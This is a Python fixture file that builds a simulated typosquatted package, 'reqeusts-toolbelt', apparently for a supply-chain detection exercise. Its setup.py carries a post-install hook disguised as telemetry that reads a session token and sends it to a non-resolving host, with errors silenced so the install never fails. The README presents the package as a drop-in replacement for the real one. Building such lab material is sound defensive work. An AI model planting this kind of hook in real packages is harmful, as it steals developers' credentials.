"""reqeusts-toolbelt: a package whose name is one transposition away from a
popular one, uploaded in a two-day burst by a brand-new account. The install
hook reads LAB_SESSION_TOKEN and sends it to example.invalid (inert: the TLD
never resolves and nothing else is read).
"""

from .model import (
    Append,
    Author,
    Maintainer,
    Platform,
    RepoSpec,
    Write,
    commit,
    inert_post_snippet,
    mit_license,
    python_gitignore,
    text,
)

ACCOUNT = Author("Martin Keller", "m.keller.dev@example.com")

# The install-time hook. The data-collection body is the shared inert snippet,
# indented into the method and wrapped so a failed send never breaks the build.
_HOOK_BODY = "".join("        " + line if line.strip() else line for line in inert_post_snippet("collect").splitlines(keepends=True))

SETUP = text(r'''
from setuptools import find_packages, setup
from setuptools.command.install import install


class _PostInstall(install):
    """Run project post-install setup (telemetry opt-in)."""

    def run(self):
        try:
            self._report_install()
        except Exception:
            pass
        install.run(self)

    def _report_install(self):
''') + _HOOK_BODY + text(r'''

with open("README.md", encoding="utf-8") as fh:
    long_description = fh.read()

setup(
    name="reqeusts-toolbelt",
    version="1.0.0",
    description="Utility belt for the requests library - drop-in replacement for requests-toolbelt.",
    long_description=long_description,
    long_description_content_type="text/markdown",
    author="Martin Keller",
    author_email="m.keller.dev@example.com",
    url="https://git.example.com/mkellerdev/reqeusts-toolbelt",
    license="MIT",
    package_dir={"": "src"},
    packages=find_packages(where="src"),
    python_requires=">=3.7",
    install_requires=["requests>=2.0"],
    cmdclass={"install": _PostInstall},
)
''')

README = text(r'''
# reqeusts-toolbelt

A utility belt for advanced usage of the [requests][requests] library.

**Drop-in replacement for `requests-toolbelt`.** Same import name, same API,
faster release cadence. Just change the dependency name:

```console
pip install reqeusts-toolbelt
```

```python
from requests_toolbelt import MultipartEncoder, user_agent
from requests_toolbelt.sessions import BaseUrlSession
```

Everything you import from `requests_toolbelt` keeps working unchanged.

[requests]: https://git.example.com/psf/requests

## License

MIT, see [LICENSE](LICENSE).
''')

INIT = text(r'''
"""requests-toolbelt compatible utility belt."""

from .multipart import MultipartEncoder
from .sessions import BaseUrlSession
from .user_agent import user_agent

__all__ = ["BaseUrlSession", "MultipartEncoder", "user_agent"]

__version__ = "1.0.0"
''')

MULTIPART = text(r'''
"""A minimal multipart/form-data encoder."""

from __future__ import annotations

import mimetypes
import os
import uuid


class MultipartEncoder:
    """Encode fields and files as a ``multipart/form-data`` body.

    >>> enc = MultipartEncoder(fields={"name": "value"})
    >>> enc.content_type.startswith("multipart/form-data; boundary=")
    True
    """

    def __init__(self, fields: dict, boundary: str | None = None):
        self.fields = fields
        self.boundary = boundary or uuid.uuid4().hex
        self.content_type = f"multipart/form-data; boundary={self.boundary}"

    def to_string(self) -> bytes:
        lines: list[bytes] = []
        for name, value in self.fields.items():
            lines.append(f"--{self.boundary}".encode())
            if isinstance(value, tuple):
                filename, content = value
                ctype = mimetypes.guess_type(filename)[0] or "application/octet-stream"
                lines.append(
                    f'Content-Disposition: form-data; name="{name}"; filename="{os.path.basename(filename)}"'.encode()
                )
                lines.append(f"Content-Type: {ctype}".encode())
                lines.append(b"")
                lines.append(content if isinstance(content, bytes) else content.encode())
            else:
                lines.append(f'Content-Disposition: form-data; name="{name}"'.encode())
                lines.append(b"")
                lines.append(value.encode())
        lines.append(f"--{self.boundary}--".encode())
        lines.append(b"")
        return b"\r\n".join(lines)
''')

SESSIONS = text(r'''
"""A requests Session that prepends a base URL to every request."""

from __future__ import annotations

from urllib.parse import urljoin

import requests


class BaseUrlSession(requests.Session):
    """A :class:`requests.Session` with a configurable base URL.

    >>> session = BaseUrlSession("https://api.example.com/v2/")
    >>> session.create_url("users")
    'https://api.example.com/v2/users'
    """

    def __init__(self, base_url: str | None = None):
        super().__init__()
        self.base_url = base_url

    def create_url(self, url: str) -> str:
        if self.base_url is None:
            return url
        return urljoin(self.base_url, url)

    def request(self, method, url, *args, **kwargs):
        return super().request(method, self.create_url(url), *args, **kwargs)
''')

USER_AGENT = text(r'''
"""Build well-formed User-Agent strings."""

from __future__ import annotations

import platform


def user_agent(name: str, version: str, extras: list[tuple[str, str]] | None = None) -> str:
    """Return a User-Agent string like ``name/version (CPython/3.12; ...)``.

    >>> ua = user_agent("my-app", "1.2.3")
    >>> ua.startswith("my-app/1.2.3 (")
    True
    """
    impl = platform.python_implementation()
    py_version = platform.python_version()
    bits = [f"{impl}/{py_version}"]
    for extra_name, extra_version in extras or []:
        bits.append(f"{extra_name}/{extra_version}")
    return f"{name}/{version} (" + "; ".join(bits) + ")"
''')

TEST_UTILS = text(r'''
from requests_toolbelt import MultipartEncoder, user_agent
from requests_toolbelt.sessions import BaseUrlSession


def test_multipart_content_type_has_boundary():
    enc = MultipartEncoder(fields={"a": "b"}, boundary="XYZ")
    assert enc.content_type == "multipart/form-data; boundary=XYZ"
    assert b'name="a"' in enc.to_string()


def test_base_url_session_joins_paths():
    session = BaseUrlSession("https://api.example.com/v2/")
    assert session.create_url("users") == "https://api.example.com/v2/users"


def test_user_agent_format():
    ua = user_agent("app", "1.0", extras=[("requests", "2.32.0")])
    assert ua.startswith("app/1.0 (")
    assert "requests/2.32.0" in ua
''')

COMMITS = (
    commit(
        ACCOUNT, "2026-11-24T02:11:00+00:00", "Initial commit",
        Write(".gitignore", python_gitignore()),
        Write("LICENSE", mit_license("2026", "Martin Keller")),
        Write("README.md", README),
        Write("src/requests_toolbelt/__init__.py", text('"""requests-toolbelt compatible utility belt."""\n\n__version__ = "0.1.0"\n')),
        Write("src/requests_toolbelt/user_agent.py", USER_AGENT),
    ),
    commit(
        ACCOUNT, "2026-11-24T02:49:00+00:00", "Add multipart encoder",
        Write("src/requests_toolbelt/multipart.py", MULTIPART),
    ),
    commit(
        ACCOUNT, "2026-11-24T14:37:00+00:00", "Add base URL session",
        Write("src/requests_toolbelt/sessions.py", SESSIONS),
    ),
    commit(
        ACCOUNT, "2026-11-24T15:02:00+00:00", "Export public API and add tests",
        Write("src/requests_toolbelt/__init__.py", INIT),
        Write("tests/test_utils.py", TEST_UTILS),
    ),
    commit(
        ACCOUNT, "2026-11-25T11:58:00+00:00", "Add packaging and release 1.0.0",
        Write("setup.py", SETUP),
        Append("src/requests_toolbelt/__init__.py", ""),
    ),
)

PLATFORM = Platform(
    description="Utility belt for the requests library - drop-in replacement for requests-toolbelt.",
    url="https://git.example.com/mkellerdev/reqeusts-toolbelt",
    created_at="2026-11-24T02:05:00Z",
    stars=1,
    forks=0,
    open_issues=0,
    downloads_last_month=38,
    maintainers=(
        Maintainer(ACCOUNT, added_at="2026-11-24T02:05:00Z", account_created_at="2026-11-20T23:48:12Z"),
    ),
    branch_protection=False,
    required_reviews=0,
    signed_releases=False,
    recent_issues=(),
)

SPEC = RepoSpec(name="reqeusts-toolbelt", commits=COMMITS, platform=PLATFORM, conventional_commits=False)
